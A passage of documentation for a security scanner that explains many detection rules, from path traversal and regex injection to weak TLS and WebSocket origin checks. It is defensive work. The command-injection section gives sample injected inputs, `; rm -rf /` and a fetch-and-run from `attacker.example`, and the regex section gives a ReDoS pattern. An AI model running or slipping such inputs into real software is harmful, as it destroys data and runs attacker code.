| Java, Kotlin | `entry.getName()` (`ZipEntry`, `TarArchiveEntry`), `header.getFileName()` (zip4j) | `new File(dir, name)`, `Paths.get`, `resolve`, `FileUtils.resolveFile`, `File.separator` |
| C# | `entry.FullName`, `entry.Name`, `entry.Key` | `Path.Combine`, `ExtractToFile`, `File.Create`, `new FileStream` |
| Ruby | `entry.name`, `entry.full_name` (rubyzip, RubyGems) | `File.join`, `File.expand_path`, `File.open`, `entry.extract` |

The rule follows a name assigned from an entry, as in `name := f.Name` or `entryName = path.normalize(entry.entryName)`, and variables named `entryName`. A file only counts when the patch shows an archive API, such as `archive/zip`, `ZipEntry`, `tarfile`, or `adm-zip`, since `entry.path` and `f.Name` are common names elsewhere.

It also reports Python's `tarfile` `extract()` and `extractall()` called without a `filter`. Before Python 3.14, tarfile writes `../` paths, absolute paths, and links as they are unless a filter such as `filter="data"` is given. zipfile drops such paths itself, so `ZipFile.extractall` is not reported.

These are not reported:

- A path with a check within 30 lines before or 12 lines after it, in the same hunk: `startsWith` or `startswith`, Go's `strings.HasPrefix` or `filepath.IsLocal`, `getCanonicalPath`, `toRealPath`, `path.relative`, `os.path.commonpath`, `is_relative_to`, a `..` test, or a helper named for the check, such as `sanitizeExtractPath`, `CheckPath`, `check_path`, `is_within_directory`, `containsDotDot`, `is_subpath`, or Django's `target_filename`.
- A name reduced to its last part, with `path.basename`, `filepath.Base`, `os.path.basename`, `Path.GetFileName`, or `FilenameUtils.getName`, or joined below `/` first, as in tar-fs's `path.join(cwd, path.join("/", header.name))`.
- yauzl's `entry.fileName`, since yauzl rejects `..` and absolute paths itself, and a tar archive whose `extraction_filter` is set.
- Comment lines, documentation, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On versions of adm-zip, unzipper, zt-zip, zip4j, plexus-archiver, and codeclysm/extract with a known Zip Slip vulnerability, the rule reports the extraction code. On the versions that fixed it, it does not, except zt-zip's `Zips` builder, which still joins the entry name without a check. On about 95,000 files of other library and application code, it reports one file: a build script that falls back to `tar.extractall` without a filter on older Pythons.

## Regular Expression Injection

### `rules.regexInjection.enabled`

The `regex-injection` rule reports one warning per file that compiles a regular expression from a request value without escaping it. The person sending the request then writes the pattern: `(a+)+$` can take exponential time to fail on a long input and hold the server or the database (ReDoS), and `.*` matches every record a search was meant to filter.

| Language | Calls read |
| --- | --- |
| JavaScript, TypeScript | `new RegExp(...)`, `RegExp(...)` |
| Python | `re.compile`, `re.match`, `re.search`, `re.fullmatch`, `re.findall`, `re.finditer`, `re.sub`, `re.split`, and the same in `regex`, and Django lookups such as `title__regex=` and `title__iregex=` |
| Ruby | `Regexp.new`, `Regexp.compile`, and values interpolated into a literal, as in `/#{params[:q]}/` |
| Java, Kotlin | `Pattern.compile`, `Pattern.matches`, and String's `matches`, `replaceAll`, `replaceFirst`, and `split`, which read a pattern; Kotlin's `Regex(...)` and `toRegex()` |
| C# | `new Regex(...)`, and the pattern argument of `Regex.IsMatch`, `Match`, `Matches`, `Replace`, and `Split` |
| PHP | `preg_match`, `preg_match_all`, `preg_replace`, `preg_replace_callback`, `preg_split`, `preg_grep` |
| MongoDB | `$regex` in a filter, in JavaScript, Python, PHP, and Ruby |

Request values are the ones `untrusted-input` reads, such as `req.query`, `req.body`, `request.args`, `request.GET`, Rails' `params`, `$_GET`, and, in Java, `request.getParameter`. The rule follows names assigned or destructured from them within 30 lines, as in `const { q } = req.query` followed by `new RegExp(q)`.

These are not reported:

- Values escaped first, with `escapeRegExp`, `_.escapeRegExp`, `escape-string-regexp`, `RegExp.escape`, `re.escape`, `Regexp.escape`, `Pattern.quote`, `Regex.Escape`, or `preg_quote`, including names assigned an escaped value.
- Request values matched against a fixed pattern, as in `/^[a-z]+$/.test(req.query.name)` or `Regex.IsMatch(Request.Query["q"], "^[a-z]+$")`.
- Go's `regexp` and Rust's `regex`, which match in linear time, and String's `match` and `search` in JavaScript, since other objects have methods with those names.
- Comment lines, documentation, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 98,000 files of library and application code, the rule reports none. Keystone's sign-in, which escapes the email before it builds a pattern, is not reported.

## Electron Security

### `rules.electronSecurity.enabled`

The `electron-security` rule reports one finding per file that weakens the isolation between the web content an Electron window shows and the user's computer. Most of Electron's security rests on its window defaults; with them turned off, a script injected into a page, through cross-site scripting or a URL the window loads, can call Node.js and run commands as the user.

| Setting | Severity |
| --- | --- |
| `nodeIntegration: true`, `nodeIntegrationInWorker: true`, `nodeIntegrationInSubFrames: true` | High |
| `contextIsolation: false` | High |
| `webSecurity: false` | High |
| `app.commandLine.appendSwitch("ignore-certificate-errors")` or `"disable-web-security"` | High |
| A `certificate-error` handler or `setCertificateVerifyProc` that calls `callback(true)` or `callback(0)`, accepting every certificate | High |
| `<webview nodeintegration>`, `<webview disablewebsecurity>` | High |
| `sandbox: false`, `allowRunningInsecureContent: true`, `experimentalFeatures: true`, `enableRemoteModule: true` | Warning |
| `appendSwitch("no-sandbox")` or `"allow-running-insecure-content"` | Warning |

The finding is high risk when any of its lines is. Settings are read in JavaScript, TypeScript, HTML, Vue, Svelte, and JSON files, as properties or quoted keys, and only when the patch shows Electron: `BrowserWindow`, `BrowserView`, `WebContentsView`, `webPreferences`, `electron`, or a `<webview>` tag, since an iframe's `sandbox` or Puppeteer's options use the same names.

These are not reported: the safe values, such as `nodeIntegration: false` or `contextIsolation: true`, a `certificate-error` handler that calls `callback(false)`, text that mentions a setting, such as a message, comment lines, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 40 npm packages that open Electron windows, the rule reports the dialog and window helpers that turn on `nodeIntegration` and turn off `contextIsolation` or `webSecurity`, such as electron-prompt, electron-about-window, electron-alert, electron-progressbar, and electron-dialogs, electron-pdf's option to accept every certificate, and electron-vite's templates, which set `sandbox: false`. Electron Forge's template, which shows `nodeIntegration: true` in a comment, is not reported. On about 98,000 files of other code, it reports none.

## Unsafe Reflection

### `rules.unsafeReflection.enabled`

The `unsafe-reflection` rule reports, as high risk, one finding per file that loads a module or class, or calls a method, by a name that comes from the request. The person sending the request then chooses the code that runs: a module such as `child_process`, a class such as `Kernel`, or a method such as `eval`, `system`, `destroy`, or `constructor`.

| Language | Calls read |
| --- | --- |
| JavaScript, TypeScript | `require(...)`, `import(...)`, and a method looked up by name and called, as in `res[req.query.output](result)` |
| Python | `importlib.import_module`, `__import__`, `getattr(object, name)`, and `globals()[name]` |
| Ruby | `constantize` and `safe_constantize` on the name, `const_get`, `send`, `public_send`, `__send__`, `method`, and `try` |
| Java, Kotlin | `Class.forName`, `loadClass`, `getMethod`, `getDeclaredMethod` |
| C# | `Type.GetType`, `Assembly.Load`, `GetMethod`, `Activator.CreateInstance` |
| PHP | `call_user_func`, `call_user_func_array`, `new $class()`, `$function()`, `$object->$method()` |
| Go | `MethodByName` |

Request values are the ones `untrusted-input` reads, and the rule follows names assigned or destructured from them within 30 lines.

These are not reported:

- A name checked against a list within 10 lines before the call: `%w[...].include?(name)`, `name in ALLOWED`, `in_array($name, $allowed)`, `allowed.includes(name)`, `name in table`, `hasOwnProperty`, or any name with `allow`, `whitelist`, or `permitted` in it.
- A method looked up in a table named as one, such as `handlers[name]`, `converters[type]`, or `sectionToController[section]`, which maps names to fixed functions.
- A fixed name, as in `getattr(view, 'ordering')`, and a name after a fixed prefix, as in `getattr(actions, f"on_{name}")`, which only reaches methods with that prefix. A path such as `` require(`./plugins/${name}`) `` is still reported, since `../` leaves the directory.
- Comment lines, documentation, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 99,000 files of library and application code, the rule reports four: mongodb-rest calling `res[req.query.output]`, next-auth calling a logger method named in the request body, NodeBB loading a theme's `theme.json` from a directory the request names, and Rails' actionable exceptions, which run `safe_constantize` on a request parameter.

## Command Injection

### `rules.commandInjection.enabled`

The `command-injection` rule reports, as high risk, one finding per file that runs a command with a value from the request in the program it runs or in the text a shell parses. A request can then add `; rm -rf /`, `$(curl attacker.example | sh)`, or another program, and run it on the server. `risky-api` warns about every call that starts a shell; this rule reports the ones a request value reaches.

| Language | Calls read |
| --- | --- |
| JavaScript, TypeScript | `exec`, `execSync`, `spawn`, `spawnSync`, `execFile`, `execFileSync`, as bare calls or on `child_process`, `cp`, or shelljs's `shell`, and execa's `execa` and `execaCommand`: the first argument |
| Python | `os.system`, `os.popen`, `subprocess.getoutput`, and `subprocess.run`, `call`, `check_call`, `check_output`, and `Popen`: the first argument with `shell=True`, or a single string naming the program without it |
| Ruby | `system`, `exec`, `spawn`, `IO.popen`, and `Open3` calls: the first argument; backticks and `%x(...)` with interpolation |
| PHP | `exec`, `shell_exec`, `system`, `passthru`, `popen`, `proc_open`, `pcntl_exec`, and backticks |
| Java, Kotlin | `Runtime.getRuntime().exec` and `ProcessBuilder`: every argument |
| Go | `exec.Command`: the program, or the script of `exec.Command("sh", "-c", script)` |
| C# | `Process.Start` and `ProcessStartInfo.Arguments` |

Request values are the ones `untrusted-input` reads, and the rule follows names assigned or destructured from them within 30 lines.

These are not reported:

- A fixed program with the request value as a separate argument and no shell, as in `execFile("git", ["log", ref])`, `subprocess.run(["git", "log", ref])`, Ruby's `system("git", "log", ref)`, or Go's `exec.Command("ping", "-c", "1", host)`. The request then chooses an argument, not a command.
- Values quoted for a shell, with `shlex.quote`, `escapeshellarg`, `escapeshellcmd`, `Shellwords.escape`, or `shellescape`, and values turned into numbers, with `int`, `parseInt`, `Number`, `intval`, `to_i`, `Integer.parseInt`, or `strconv.Atoi`.
- Commands built from values that do not come from the request, other methods named `exec`, such as `pattern.exec(text)`, comment lines, documentation, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 99,000 files of library and application code, the rule reports none: libraries receive commands as arguments of their own functions, which the rule does not follow.

## Weak Password Hashing

### `rules.weakPasswordHashing.enabled`

The `weak-password-hashing` rule warns, once per file, about bcrypt, PBKDF2, and scrypt called with a work factor below current advice. These functions are slow on purpose, so that a leaked hash takes years to guess; with too little work, a GPU guesses common passwords in hours.

| Function | Reported below | Calls read |
| --- | --- | --- |
| bcrypt | a cost of 10 | `bcrypt.hash`, `hashSync`, `genSalt`, `genSaltSync` (bcrypt and bcryptjs), Python's `bcrypt.gensalt`, Java's `BCrypt.gensalt` and `BCryptPasswordEncoder`, Go's `bcrypt.GenerateFromPassword`, PHP's `password_hash` with `cost`, Ruby's `BCrypt::Password.create` with `cost:` |
| PBKDF2 | 100,000 iterations | Node.js `pbkdf2` and `pbkdf2Sync`, Python's `hashlib.pbkdf2_hmac` and `PBKDF2HMAC(iterations=...)`, Java's `PBEKeySpec`, .NET's `Rfc2898DeriveBytes` and `KeyDerivation.Pbkdf2`, Go's `pbkdf2.Key`, PHP's `hash_pbkdf2`, Ruby's `OpenSSL::PKCS5.pbkdf2_hmac` |
| scrypt | N of 16,384 (2^14) | Node.js `scrypt` and `scryptSync` with `N` or `cost`, Python's `hashlib.scrypt` and `Scrypt` with `n`, Go's `scrypt.Key` |

OWASP's current advice is a bcrypt cost of 10 or more and 600,000 PBKDF2-SHA256 iterations; the rule reports PBKDF2 below 100,000, which most code written before that advice uses, so that older settings stand out without reporting every one.

Only values written in the call, such as `1000`, `10_000`, `1e4`, `2 ** 10`, or `1 << 10`, names given a number in the same patch, as in `const ITERATIONS = 1000`, and Go's `bcrypt.MinCost` are read. Values from configuration, environment variables, or expressions are not. Test files matched by `rules.missingTests.testGlobs` and fixture directories are skipped, because tests lower the cost on purpose to run fast, and so are comment lines, documentation, TypeScript declaration files, and minified files.

On about 99,000 files of library and application code, the rule reports three: encrypt-with-password, which runs PBKDF2 once with a fixed salt, Spring Security's `AesBytesEncryptor`, which uses 1,024 PBKDF2-SHA1 iterations, and Flyway's license encryption, which uses 65,536.

## JWT Expiry

### `rules.jwtWithoutExpiry.enabled`

The `jwt-without-expiry` rule warns, once per file, about JSON Web Tokens issued without an expiry. A token that leaks, through a log, a browser's storage, or a former employee, then works for as long as the signing key does, and the only way to revoke it is to change the key and sign everyone out.

| Library | Read | Expiry |
| --- | --- | --- |
| jsonwebtoken | `jwt.sign({ ... }, key)` and `jwt.sign({ ... }, key, { ... })` | `expiresIn` in the options, or `exp` in the claims |
| jose | `new SignJWT({ ... })` chained up to `.sign(...)` | `.setExpirationTime(...)` |
| PyJWT | `jwt.encode({ ... }, key)` | an `"exp"` claim |
| ruby-jwt | `JWT.encode({ ... }, key)` | an `exp` claim |
| golang-jwt | `jwt.NewWithClaims(method, jwt.MapClaims{ ... })` or `jwt.RegisteredClaims{ ... }` | `"exp"` or `ExpiresAt` |
| jjwt, java-jwt | `Jwts.builder()` up to `.compact()`, `JWT.create()` up to `.sign(...)` | `.setExpiration(...)`, `.expiration(...)`, `.withExpiresAt(...)` |
| .NET | `new JwtSecurityToken(...)`, `new SecurityTokenDescriptor { ... }` | `expires:`, `Expires =` |

A call is read over the next 15 lines of the hunk, so claims and options written over several lines count. The calls are found before redaction, which rewrites lines such as `const token = jwt.sign({` because of the name.

These are not reported:

- Claims or options held in a name, as in `jwt.sign(payload, secret)` or `jwt.sign({ ... }, key, JWT_OPTIONS)`, which may set the expiry elsewhere, and builder chains that do not end within 15 lines.
- Authlib's `jwt.encode(header, payload, key)`, whose first argument is the header, Python doctest examples, comment lines, documentation, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 99,000 files of library and application code, the rule reports one: Uptime Kuma's login, which issues tokens that never expire. Ghost's member, scheduling, and Featurebase tokens, which set `expiresIn` or `exp`, are not reported.

## Weak TLS

### `rules.weakTls.enabled`

The `weak-tls` rule warns, once per file, about TLS settings that allow SSL 3, TLS 1.0, or TLS 1.1, or cipher suites that are broken. Attacks such as POODLE, BEAST, and Sweet32 break these protocols and suites, or downgrade a connection to them, and current browsers, PCI DSS, and most compliance programs no longer accept them.

| Where | Read |
| --- | --- |
| Node.js | `minVersion: "TLSv1"` or `"TLSv1.1"`, `secureProtocol: "TLSv1_method"` and the other old methods |
| Python | `ssl_version=`, `protocol=`, `minimum_version =`, or `maximum_version =` set to `ssl.PROTOCOL_TLSv1`, `PROTOCOL_TLSv1_1`, `PROTOCOL_SSLv3`, or `TLSVersion.TLSv1`, and `SSLContext(ssl.PROTOCOL_TLSv1)` |
| Go | `MinVersion` or `MaxVersion` set to `tls.VersionTLS10`, `VersionTLS11`, or `VersionSSL30` |
| Java, Kotlin | `SSLContext.getInstance("TLSv1")`, `"TLSv1.1"`, or `"SSLv3"`, and `setEnabledProtocols` with one of them |
| C# | `SslProtocols.Tls`, `Tls11`, `Ssl2`, `Ssl3`, and the same in `SecurityProtocolType` |
| Ruby, PHP | `ssl_version = :TLSv1`, `min_version = :TLS1` or `OpenSSL::SSL::TLS1_VERSION`, `STREAM_CRYPTO_METHOD_TLSv1_0_CLIENT`, `CURL_SSLVERSION_TLSv1_0` |
| nginx, Apache, Spring | `ssl_protocols` with `TLSv1` or `TLSv1.1`, `SSLProtocol` that turns them on or uses `all` without `-TLSv1`, and `server.ssl.enabled-protocols` |
| Cipher lists | `ssl_ciphers`, `SSLCipherSuite`, and a `ciphers` option that adds RC4, DES, 3DES, NULL, export, or anonymous suites; suites removed with `!` or `-` do not count |
| AWS | `ssl_policy` set to `ELBSecurityPolicy-2016-08`, `2015-05`, `TLS-1-0-2015-04`, or `TLS-1-1-2017-01`, and CloudFront's `minimum_protocol_version` set to `SSLv3`, `TLSv1`, `TLSv1_2016`, or `TLSv1.1_2016` |

`min_tls_version` and the similar settings of Azure and Google Cloud resources are reported by `insecure-infrastructure`, and RC4 or DES used to encrypt data directly by `weak-crypto`.

These are not reported: TLS 1.2 and 1.3 settings, `"TLS"` in Java, which negotiates the highest version, Python compatibility tables that map the old constants, as urllib3's do, text in Python docstrings, comment lines, documentation, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 99,000 files of library and application code, the rule reports none.

## Security Headers

### `rules.securityHeaders.enabled`

The `security-headers` rule warns, once per file, about response headers that a change turns off or weakens. These headers are a second layer: a Content-Security-Policy keeps an injected script from running when an escaping bug lets one in, `X-Frame-Options` and `frame-ancestors` keep other sites from framing a page to trick users into clicks, HSTS keeps browsers from falling back to plain HTTP, and `nosniff` keeps them from running an upload as a script.

| Where | Read |
| --- | --- |
| helmet | `contentSecurityPolicy: false`, `frameguard: false` or `xFrameOptions: false`, `hsts: false` or `strictTransportSecurity: false`, and `noSniff: false` or `xContentTypeOptions: false` |
| Headers in code | `X-Frame-Options` removed with `removeHeader`, `remove`, `delete`, or `Del`, or set to `ALLOWALL` |
| Django | `SECURE_SSL_REDIRECT = False`, `SECURE_HSTS_SECONDS = 0`, `SECURE_CONTENT_TYPE_NOSNIFF = False`, `X_FRAME_OPTIONS` set to anything but `DENY` or `SAMEORIGIN`, and `@xframe_options_exempt` |
| Flask-Talisman | `content_security_policy=None` or `False`, and `force_https`, `strict_transport_security`, or `content_type_nosniff` set to `False` |
| Rails | `config.force_ssl = false`, and `X-Frame-Options` deleted from `default_headers` or set to `ALLOWALL` |
| Spring Security | `headers().disable()`, and `frameOptions()`, `httpStrictTransportSecurity()`, or `contentTypeOptions()` turned off with `.disable()` or a lambda that calls it |
| Content-Security-Policy | `script-src` or `default-src` that allows `'unsafe-inline'`, `'unsafe-eval'`, or `*`, in a header, a `<meta>` tag, nginx's `add_header`, helmet's `scriptSrc` and `defaultSrc`, django-csp's `CSP_SCRIPT_SRC` and `CSP_DEFAULT_SRC`, and Rails' `policy.script_src :unsafe_inline` |

`'unsafe-inline'` in `style-src` is not reported, since it lets in styles and not scripts. Turning off CSRF protection, such as `@csrf_exempt`, is reported by `disabled-security-check`, and CORS and cookie settings by `insecure-web-config`.

These are not reported: files whose path names development, local, test, CI, example, sample, or demo code, such as `settings/local.py` or `config/environments/development.rb`, Django's own `global_settings.py`, text in Python docstrings, comment lines, documentation, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 99,000 files of library and application code, the rule reports one: Directus, which adds `'unsafe-eval'` to helmet's `scriptSrc`. Django's decorator docstrings and its defaults file are not reported.

## Debug Endpoints

### `rules.debugEndpoint.enabled`

The `debug-endpoint` rule reports, once per file, diagnostic endpoints and debuggers that a change exposes outside development. They are meant for a developer's machine, and in production they give whoever reaches them secrets from settings or memory, the app's internals, or a way to run code.

| Reported | Severity | Read |
| --- | --- | --- |
| Spring Boot Actuator endpoints that show settings or memory, or let a caller shut the app down | High | `management.endpoints.web.exposure.include` with `*`, `env`, `configprops`, `heapdump`, `threaddump`, `logfile`, `sessions`, `jolokia`, `shutdown`, `gateway`, or `httptrace`, in properties or under YAML's `exposure:`; `show-values: ALWAYS` for `env` or `configprops`; `management.endpoint.shutdown.enabled=true`; and Boot 1's `management.security.enabled=false` and `endpoints.sensitive=false` |
| The Node.js inspector on every network interface | High | `--inspect=0.0.0.0` and `--inspect-brk=0.0.0.0`, with or without a port, in `package.json`, Dockerfiles, Compose files, Procfiles, and shell scripts |
| Go's pprof handlers on the default server | Warning | `import _ "net/http/pprof"`, which registers `/debug/pprof` on `http.DefaultServeMux` |
| A developer error page outside development | Warning | ASP.NET Core's `UseDeveloperExceptionPage()` and `UseDatabaseErrorPage()`, and the `errorhandler` package's middleware, with no environment check in the 4 lines before |
| GraphQL introspection | Warning | `introspection: true` in a file that starts Apollo Server, GraphQL Yoga, Mercurius, NestJS's `GraphQLModule`, or express-graphql |
| `phpinfo()` | Warning | A call to `phpinfo()`, which prints the server's settings, modules, and environment |

These are not reported: Actuator's `health`, `info`, `metrics`, and `prometheus`; the inspector bound to `127.0.0.1`; introspection with a plugin or validation rule within 6 lines that decides who may introspect, such as Parse Server's `IntrospectionControlPlugin` or graphql-js' `NoSchemaIntrospectionCustomRule`; a handler of the app's own named `errorHandler`; files whose path names development, local, test, CI, example, sample, or demo code, such as `application-dev.yml`; benchmark directories; comment lines; documentation; TypeScript declaration files; minified files; test files matched by `rules.missingTests.testGlobs`; and fixture directories.

On about 99,000 files of library and application code, the rule reports none. gRPC's benchmark servers, which import pprof, and Parse Server's GraphQL server, which leaves introspection to a plugin, are not reported.

## Mobile App Settings

### `rules.mobileSecurity.enabled`

The `mobile-security` rule reports, once per file, Android and iOS settings that weaken an app's transport security or open its WebViews to other pages and files.

| Reported | Severity | Read |
| --- | --- | --- |
| A WebView that loads pages despite certificate errors | High | `handler.proceed()` in a file that overrides `onReceivedSslError` |
| A debuggable Android build | High | `android:debuggable="true"` in `AndroidManifest.xml` |
| WebView pages from `file://` URLs that can read other files and origins | High | `setAllowUniversalAccessFromFileURLs(true)` and `setAllowFileAccessFromFileURLs(true)`, Kotlin's `allowUniversalAccessFromFileURLs = true`, and react-native-webview's `allowUniversalAccessFromFileURLs` and `allowFileAccessFromFileURLs` props |
| Plain HTTP traffic | Warning | `android:usesCleartextTraffic="true"`, `cleartextTrafficPermitted="true"` on a network security config's `<base-config>`, `NSAllowsArbitraryLoads` or `NSAllowsArbitraryLoadsInWebContent` set to `<true/>` in an `Info.plist`, and `usesCleartextTraffic`, `NSAllowsArbitraryLoads`, or Capacitor's `cleartext` set to `true` in `app.json`, `app.config`, or `capacitor.config` |
| Trust in certificate authorities the user installs | Warning | `<certificates src="user" />` in a network security config, outside `<debug-overrides>` |
| HTTP content inside HTTPS pages | Warning | `MIXED_CONTENT_ALWAYS_ALLOW`, react-native-webview's `mixedContentMode="always"`, and Capacitor's `allowMixedContent: true` |
| WebView remote debugging | Warning | `setWebContentsDebuggingEnabled(true)`, WKWebView's `isInspectable = true`, react-native-webview's `webviewDebuggingEnabled`, and Capacitor's `webContentsDebuggingEnabled: true` |

In code, a setting is not reported when a condition or debug check comes in the 3 lines before it or opens the block it is in, such as `if (BuildConfig.DEBUG)`, `#if DEBUG`, `__DEV__`, or a check of `FLAG_DEBUGGABLE`. Libraries such as react-native-webview, Cordova, and Capacitor put these settings behind an option or a debug build, and the rule reports what an app turns on for every build.

These are not reported: `cleartextTrafficPermitted` on a `<domain-config>`, which names its hosts; `handler.proceed(user, password)` for HTTP authentication; Android's `src/debug/` source set; files whose path names development, local, test, CI, example, sample, or demo code; comment lines; documentation; TypeScript declaration files; minified files; test files matched by `rules.missingTests.testGlobs`; and fixture directories.

On about 18,000 files of React Native, Capacitor, Cordova, and Expo packages, which ship Android and iOS code, and on the other 99,000 files of library and application code, the rule reports none. The settings these libraries turn on behind an option or a debug check are not reported.

## Temporary Files

### `rules.insecureTempFile.enabled`

The `insecure-temp-file` rule warns, once per file, about temporary files whose names another user on the same machine can guess or claim first. A function that returns a name without creating the file leaves a gap in which someone else can create that file, or a symbolic link with its name, and a fixed path in a shared `/tmp` is known in advance. Either way, the program can end up writing what it meant to keep private into a file another user reads, or overwriting a file that the link points to.

| Reported | Read |
| --- | --- |
| A name made without the file | Python `tempfile.mktemp()`, a bare `mktemp()` after `from tempfile import mktemp`, and `os.tempnam()` and `os.tmpnam()`; C and C++ `tmpnam()`, `tempnam()`, and `mktemp()`; shell `mktemp -u` and `mktemp --dry-run`; Ruby `Dir::Tmpname.make_tmpname` |
| A write to a fixed path in `/tmp` | Python `open("/tmp/...", "w")`, Node.js `fs.writeFileSync`, `writeFile`, `appendFile`, and `createWriteStream`, Go `os.Create`, `os.WriteFile`, `os.OpenFile`, and `ioutil.WriteFile`, Java and Kotlin `new FileOutputStream`, `FileWriter`, and `PrintWriter`, and Ruby `File.write` and `File.open(..., "w")`, each with a literal `/tmp/` path; shell names made from the process ID, such as `/tmp/build.$$` |

These are not reported: functions that create the file with its name, such as `mkstemp()`, `NamedTemporaryFile()`, `mktemp` without `-u`, `mktemp -d`, PHP's `tempnam()`, `os.CreateTemp`, and `fs.mkdtemp`; `tmpnam_s()`; C declarations; reads from `/tmp`; paths built from a value, such as `` `/tmp/${id}.json` ``; shell redirects to fixed paths; text in Python docstrings; comment lines; documentation; TypeScript declaration files; minified files; test files matched by `rules.missingTests.testGlobs`; and fixture directories.

On about 117,000 files of library and application code, the rule reports one: libxml2's `tempnam(NULL, "lxml")`, vendored by libxmljs2.

## Host Header

### `rules.hostHeader.enabled`

The `host-header` rule reports, once per file, code that trusts the host name a client sends. The Host header, and X-Forwarded-Host in front of a proxy, are whatever the client puts in them. A password reset, email verification, or invite link built from them can point to the attacker's site: the attacker asks for a reset in the victim's name with their own host, and the victim's email carries the victim's token to it.

| Reported | Severity | Read |
| --- | --- | --- |
| A link sent by email built from the request's host | High | The host on a line that builds a URL, with a word of an email flow, such as reset, forgot, verify, confirm, activate, invite, magic, password, `send_mail`, mailer, email, or deliver, within 5 lines. Hosts are read from Node.js `req.headers.host`, `req.get("host")`, `req.hostname`, and Koa's `ctx.host`; Django `request.META["HTTP_HOST"]` and Flask `request.host`, `host_url`, and `url_root`; PHP `$_SERVER["HTTP_HOST"]` and Symfony's and Laravel's `getHost()` and `getSchemeAndHttpHost()`; Java `request.getHeader("Host")` and `getServerName()`; Go `r.Host`; Ruby `request.host`, `host_with_port`, and `base_url`; and the X-Forwarded-Host forms of each |
| Host validation turned off | Warning | Django `ALLOWED_HOSTS` with `"*"`, including as a default, and Rails `config.hosts.clear` or `config.hosts = nil` in `config/application.rb` or an environment file |

These are not reported: Django's `request.get_host()` and `build_absolute_uri()`, which check `ALLOWED_HOSTS`; hosts used outside an email flow, such as API mount paths and OAuth callbacks, and `token` or OAuth's `verifier` alone, which session and OAuth code use everywhere; setting the Host of an outgoing request, as Go clients do with `req.Host = ...`; files whose path names development, local, test, CI, example, sample, or demo code; comment lines; documentation; TypeScript declaration files; minified files; test files matched by `rules.missingTests.testGlobs`; and fixture directories.

On about 117,000 files of library and application code, the rule reports none. Vault's API client, Parse Server's mount path, Apostrophe's cross-domain sessions, and Directus's OAuth callbacks use the host outside an email flow and are not reported.

## HTML Sanitizer Settings

### `rules.unsafeHtmlConfig.enabled`

The `unsafe-html-config` rule reports, once per file, HTML sanitizers configured to let cross-site scripting through, and Markdown rendered with raw HTML and no sanitizer. Code that calls a sanitizer looks safe in review, and `unescaped-html` and `reflected-xss` treat it as sanitized, so a setting that keeps `<script>` or `onerror` defeats it without anyone noticing.

| Reported | Severity | Read |
| --- | --- | --- |
| A sanitizer that keeps scripts, event handlers, or `javascript:` links | High | sanitize-html `allowedTags: false`, `allowedAttributes: false`, and `allowVulnerableTags: true`; DOMPurify `ALLOW_UNKNOWN_PROTOCOLS: true`; bluemonday `AllowUnsafe(true)`; HTMLPurifier's `HTML.Trusted`; and an allow list that adds `script`, an `on*` attribute, or the `javascript` scheme: DOMPurify `ADD_TAGS` and `ADD_ATTR`, sanitize-html `allowedTags`, `allowedAttributes`, and `allowedSchemes`, bleach's and nh3's `tags`, `attributes`, and `protocols`, bluemonday's `AllowElements` and `AllowAttrs`, the OWASP Java sanitizer's `allowElements` and `allowAttributes`, Jsoup's `addTags` and `addAttributes`, Rails' `sanitize(..., tags:)`, and ammonia's `add_tags` |
| Raw HTML from Markdown with no sanitizer in the file | Warning | react-markdown's `rehypePlugins={[rehypeRaw]}` and old `escapeHtml={false}` in `.jsx` and `.tsx` components, mistune `escape=False`, Parsedown `setSafeMode(false)`, and league/commonmark `'html_input' => 'allow'` |

A sanitizer setting is only read in files that name the library, such as `DOMPurify`, `sanitize-html`, `bleach`, `nh3`, `bluemonday`, `HtmlPolicyBuilder`, `Jsoup`, `HTMLPurifier`, or `ammonia`, and each allow list is read up to the next option, so `FORBID_TAGS: ['script']` next to `ADD_TAGS` does not count. Raw HTML from Markdown is not reported when the file also uses a sanitizer, such as `rehype-sanitize`, `DOMPurify`, `bleach`, or `HTMLPurifier`.

These are not reported: narrow additions, such as `iframe` for embeds or `img`; build tools that render Markdown the site's own authors write, such as Astro's, MDX's, and Gatsby's `rehype-raw` and `allowDangerousHtml`, and markdown-it's `html: true` and goldmark's `WithUnsafe()`, whose output apps such as Gitea sanitize in another file; comment lines; documentation; TypeScript declaration files; minified files; test files matched by `rules.missingTests.testGlobs`; and fixture directories.

On about 14,800 source files of sanitizer and Markdown libraries and the apps that use them most, such as Ghost, Directus, Strapi, NodeBB, Parse Server, Wagtail, Django CMS, Zulip, and Gitea, the rule reports none.

## WebSocket Origins

### `rules.websocketOrigin.enabled`

The `websocket-origin` rule warns, once per file, about WebSocket servers set to accept connections from any origin. Browsers send cookies with the WebSocket handshake, and CORS does not apply to it, so the Origin header is the only thing that tells the server which site opened the socket. Without that check, any site a signed-in user visits can open the socket as that user, send messages in their name, and read the replies. This is cross-site WebSocket hijacking.

| Where | Read |
| --- | --- |
| Go | gorilla/websocket's `CheckOrigin` set to a function whose first statement is `return true`, on one line or the next, and coder/websocket's and nhooyr.io/websocket's `InsecureSkipVerify: true` and `OriginPatterns: []string{"*"}` |
| Java, Kotlin | Spring's `setAllowedOrigins("*")` and `setAllowedOriginPatterns("*")` in files that configure WebSocket, STOMP, or SockJS endpoints, and a Jakarta endpoint configurator's `checkOrigin` that returns `true` |
| Node.js | ws's `verifyClient` set to a function that returns `true` or calls back with `true` |
| Python | A Django Channels `"websocket"` route with `AuthMiddlewareStack`, `SessionMiddlewareStack`, or `CookieMiddleware` in a file without `AllowedHostsOriginValidator` or `OriginValidator` |
| Ruby | ActionCable's `disable_request_forgery_protection = true` and `allowed_request_origins` set to `/.*/`, in `config/application.rb`, `config/cable.rb`, or an environment file |
| Elixir | Phoenix's `check_origin: false` |
| C# | ASP.NET Core's `WebSocketOptions.AllowedOrigins` with `"*"` |

